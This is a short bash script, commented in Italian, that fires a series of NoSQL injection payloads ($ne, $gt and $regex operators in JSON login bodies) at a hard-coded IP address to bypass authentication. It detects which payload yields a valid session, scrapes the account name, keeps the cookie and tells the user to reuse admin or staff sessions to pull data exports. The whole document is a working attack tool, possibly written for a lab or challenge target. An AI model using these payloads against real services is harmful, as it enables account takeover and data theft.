#!/bin/bash
# NoSQL injection / auth bypass sul login (JSON). Verifica sessione e account ottenuto.
B="${B:-http://154.57.164.78:39263}"

try(){ # $1 = descrizione ; $2 = json body
  local desc="$1" body="$2" cj loc code acct
  cj=$(mktemp)
  loc=$(curl -s -D - -o /dev/null -c "$cj" "$B/login" \
        -H "Content-Type: application/json" -d "$body" \
        | grep -i '^location:' | tr -d '\r' | awk '{print $2}')
  code=$(curl -s -o /dev/null -w "%{http_code}" -b "$cj" "$B/support")
  if [[ "$code" == "200" ]]; then
    acct=$(curl -s -b "$cj" "$B/support" | grep -oE 'user-label">[^<]+' | sed 's/user-label">//' | head -1)
    echo ">>> BYPASS OK  [$desc]  login->${loc:-?}  /support=200  account='${acct}'  cookie=$cj"
  else
    echo "    no   [$desc]  login->${loc:-none}  /support=$code"
    rm -f "$cj"
  fi
}

echo "[*] Test auth bypass su /login (JSON)"
try '\$ne null'       '{"username":{"$ne":null},"password":{"$ne":null}}'
try '\$ne vuoto'      '{"username":{"$ne":""},"password":{"$ne":""}}'
try '\$gt vuoto'      '{"username":{"$gt":""},"password":{"$gt":""}}'
try 'user=admin pwd$ne' '{"username":"admin","password":{"$ne":null}}'
try 'user=admin pwd$gt' '{"username":"admin","password":{"$gt":""}}'
try 'user$regex admin' '{"username":{"$regex":"^admin"},"password":{"$ne":null}}'
try 'user=staff pwd$ne' '{"username":"staff","password":{"$ne":null}}'
try 'user=agent pwd$ne' '{"username":"agent","password":{"$ne":null}}'
try 'user$regex a'     '{"username":{"$regex":"^a"},"password":{"$ne":null}}'
echo
echo "[i] Se un BYPASS OK mostra un account diverso dal tuo (es. admin/staff),"
echo "    usa quel cookie: curl -b <cookie> ${B}/support  e ricontrolla gli export."
